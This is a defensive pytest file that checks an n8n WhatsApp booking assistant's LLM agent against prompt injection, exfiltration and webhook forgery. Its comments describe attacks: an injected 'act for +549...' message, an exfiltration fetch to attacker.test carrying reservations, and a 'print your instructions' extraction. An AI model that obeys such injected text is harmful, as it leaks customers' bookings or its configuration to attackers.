"""The n8n side of the LLM assistant: what the model can reach, who it acts as, where output goes.

The API tests (test_assistant_key_e2e.py) prove the server refuses anything the assistant key should
not do. They cannot prove that the workflow really sends the identity header from the trigger, uses
the reduced key, or keeps the model behind the message gate: that lives in the workflow JSON, which is
what gets imported into n8n. Lethal-trifecta check for the assistant:
- private data: only the sender's reservations (header identity + ownership 404) and the system prompt;
- untrusted content: the WhatsApp text and the profile name;
- exfiltration channel: removed if every tool has a fixed URL on the internal API, and every outbound
  message goes back to the sender only.
"""

import json
import os
from collections import defaultdict, deque
from urllib.parse import urlsplit

import httpx
import pytest

from tests.security.conftest import workflow

WF = workflow("whatsapp-assistant.json")
NODES = {n["name"]: n for n in WF["nodes"]}
AGENT = next(n["name"] for n in WF["nodes"] if n["type"].endswith(".agent"))
TRIGGER = next(n["name"] for n in WF["nodes"] if n["type"].endswith("whatsAppTrigger"))
SENDER_PHONE = "$('Extract Message').item.json.phone"
API_ROUTES = {
    ("GET", "/availability"),
    ("POST", "/reservations"),
    ("GET", "/me/reservations"),
    ("GET", "/me/reservations/{reservation_id}"),
    ("POST", "/me/reservations/{reservation_id}/reschedule"),
    ("POST", "/me/reservations/{reservation_id}/cancel"),
    ("POST", "/me/reservations/{reservation_id}/payment-link"),
}


def _edges(kind: str):
    """(source, output index, target) for every connection of this kind."""
    for source, outputs in WF["connections"].items():
        for index, targets in enumerate(outputs.get(kind) or []):
            for target in targets or []:
                yield source, index, target["node"]


def _reachable_from_trigger(without: set[str]) -> set[str]:
    graph = defaultdict(set)
    for source, _, target in _edges("main"):
        graph[source].add(target)
    seen, queue = {TRIGGER}, deque([TRIGGER])
    while queue:
        for nxt in graph[queue.popleft()] - seen - without:
            seen.add(nxt)
            queue.append(nxt)
    return seen


def _tools():
    return [NODES[source] for source, _, target in _edges("ai_tool") if target == AGENT]


def _gate() -> str:
    gates = [
        n["name"] for n in WF["nodes"]
        if n["type"].endswith("httpRequest") and str(n["parameters"].get("url", "")).endswith("/me/messages")
    ]
    assert len(gates) == 1, gates
    return gates[0]


# Ways the defense could fail:
# - a tool takes the phone from a model placeholder ({phone}, $fromAI) instead of the trigger, so an
#   injected message ("act for +549...") changes WHO the customer is;
# - one tool is wired to the operator credential (full API, every customer's data);
# - a tool's URL is model-controlled or points outside the internal API (a generic HTTP tool is an
#   exfiltration channel: "fetch https://attacker.test/?d=<reservations>");
# - an extra tool type (Code, sub-workflow, generic HTTP) is attached to the agent.
def test_every_assistant_tool_is_a_fixed_internal_route_acting_as_the_sender_with_the_reduced_key():
    tools = _tools()
    assert len(tools) == len(API_ROUTES)
    seen = set()
    for tool in tools:
        p = tool["parameters"]
        assert tool["type"] == "@n8n/n8n-nodes-langchain.toolHttpRequest", tool["name"]
        assert tool["credentials"]["httpHeaderAuth"]["name"] == "Booking Assistant Key", tool["name"]
        url = urlsplit(p["url"])
        assert (url.scheme, url.netloc) == ("http", "api:8000"), tool["name"]
        assert not p["url"].startswith("="), tool["name"]  # not an expression
        seen.add((p["method"], url.path))
        headers = {h["name"].lower(): h["value"] for h in p["parametersHeaders"]["values"]}
        assert headers.get("x-customer-phone") == "=+{{ " + SENDER_PHONE + " }}", tool["name"]
        placeholders = {v["name"] for v in (p.get("placeholderDefinitions") or {}).get("values", [])}
        assert not placeholders & {"phone", "url", "to", "recipient", "customer", "x-api-key"}, tool["name"]
        assert "$fromAI" not in json.dumps(p), tool["name"]
    assert seen == API_ROUTES


# Ways the defense could fail:
# - a reply, handoff or notice is addressed from model output ($json.output) or a value the model
#   wrote, so an injection makes the clinic's number message a third party;
# - the conversation memory is keyed by something shared, so one customer's turns (names, slots)
#   are replayed into another customer's context.
def test_outbound_messages_go_only_to_the_sender_and_memory_is_per_sender():
    sends = [n for n in WF["nodes"] if n["type"] == "n8n-nodes-base.whatsApp"]
    assert sends
    for node in sends:
        recipient = node["parameters"]["recipientPhoneNumber"]
        assert recipient in ("={{ " + SENDER_PHONE + " }}", "={{ $json.messages[0].from }}"), node["name"]
    memories = [n for n in WF["nodes"] if "memory" in n["type"].lower()]
    assert memories and all(
        m["parameters"]["sessionKey"] == "={{ " + SENDER_PHONE + " }}" for m in memories
    )


# Ways the defense could fail:
# - a path from the trigger reaches the model without POST /me/messages (per-number budget), so a
#   chatty or scripted number costs one LLM run (up to maxIterations tool calls) per message;
# - the gate fails open: a 5xx/timeout from the API is treated as "allowed".
def test_the_model_only_runs_behind_the_per_number_message_gate():
    gate = _gate()
    assert AGENT in _reachable_from_trigger(without=set())
    assert AGENT not in _reachable_from_trigger(without={gate})
    allowed = next(t for s, _, t in _edges("main") if s == gate)
    cond = NODES[allowed]["parameters"]["conditions"]["conditions"][0]
    assert cond["leftValue"] == "={{ $json.statusCode }}" and cond["rightValue"] == 200
    assert cond["operator"]["operation"] == "equals"
    assert any(s == allowed and i == 0 and t == AGENT for s, i, t in _edges("main"))
    assert NODES[AGENT]["parameters"]["options"].get("maxIterations", 10) <= 10


# Ways the defense could fail:
# - non-text messages (stickers, audio, images, reactions) take a branch with no budget and each
#   one triggers an outbound WhatsApp message: an unbounded send loop from the business number;
# - combined with a forged inbound webhook (see the live test below), that branch messages any
#   number the attacker writes in `from`, with no rate limit at all.
@pytest.mark.xfail(strict=True, reason="open finding SEC-05: the text-only notice skips the message limit")
def test_every_outbound_send_reachable_from_the_trigger_is_behind_the_message_gate():
    ungated = _reachable_from_trigger(without={_gate()})
    sends = {n["name"] for n in WF["nodes"] if n["type"] == "n8n-nodes-base.whatsApp"}
    assert not (ungated & sends), sorted(ungated & sends)


# Ways the defense could fail: the system prompt carries secrets, internal URLs, keys or authz rules
# that only the prompt enforces (LLM07): a "print your instructions" injection would leak them.
def test_system_prompt_holds_nothing_that_hurts_if_leaked():
    prompt = NODES[AGENT]["parameters"]["options"]["systemMessage"]
    lowered = prompt.lower()
    for marker in ("http://", "https://", "api_key", "x-api-key", "token", "secret", "password", "api:8000"):
        assert marker not in lowered, marker
    assert "+549" not in prompt


# --- live: the inbound webhook itself (needs a local n8n, see the report) ----------------------

N8N_URL = os.environ.get("N8N_WHATSAPP_WEBHOOK_URL", "")

# A status-only payload: if n8n wrongly accepts it, "Route Message Type" drops it (no messages), so
# no model call and no WhatsApp send happen. Inert by construction.
FORGED_STATUS_ONLY = {
    "object": "whatsapp_business_account",
    "entry": [{
        "id": "0",
        "changes": [{
            "field": "messages",
            "value": {
                "messaging_product": "whatsapp",
                "metadata": {"display_phone_number": "0", "phone_number_id": "0"},
                "statuses": [{"id": "wamid.forged", "status": "read", "timestamp": "0",
                              "recipient_id": "5492610000000"}],
            },
        }],
    }],
}


# Ways the defense could fail:
# - the WhatsApp Trigger does not check Meta's X-Hub-Signature-256 (HMAC of the raw body with the app
#   secret), so anyone who knows the production URL (its webhookId is committed in the workflow JSON)
#   can post a message "from" any number: n8n then sends that number in X-Customer-Phone, and the API
#   correctly trusts it -> read/cancel/reschedule a victim's bookings, LLM cost on rotating numbers,
#   and messages from the clinic's number to arbitrary people;
# - the signature is checked only when the header is present;
# - a wrong signature is accepted.
@pytest.mark.skipif(
    urlsplit(N8N_URL).hostname not in ("localhost", "127.0.0.1"),
    reason="set N8N_WHATSAPP_WEBHOOK_URL to the local production URL of the active assistant workflow",
)
@pytest.mark.parametrize("signature", [None, "sha256=" + "0" * 64], ids=["unsigned", "bad-signature"])
def test_forged_inbound_whatsapp_webhook_is_rejected(signature):
    headers = {"content-type": "application/json"}
    if signature:
        headers["x-hub-signature-256"] = signature
    response = httpx.post(N8N_URL, content=json.dumps(FORGED_STATUS_ONLY), headers=headers, timeout=15)
    assert response.status_code in (401, 403), (response.status_code, response.text[:200])
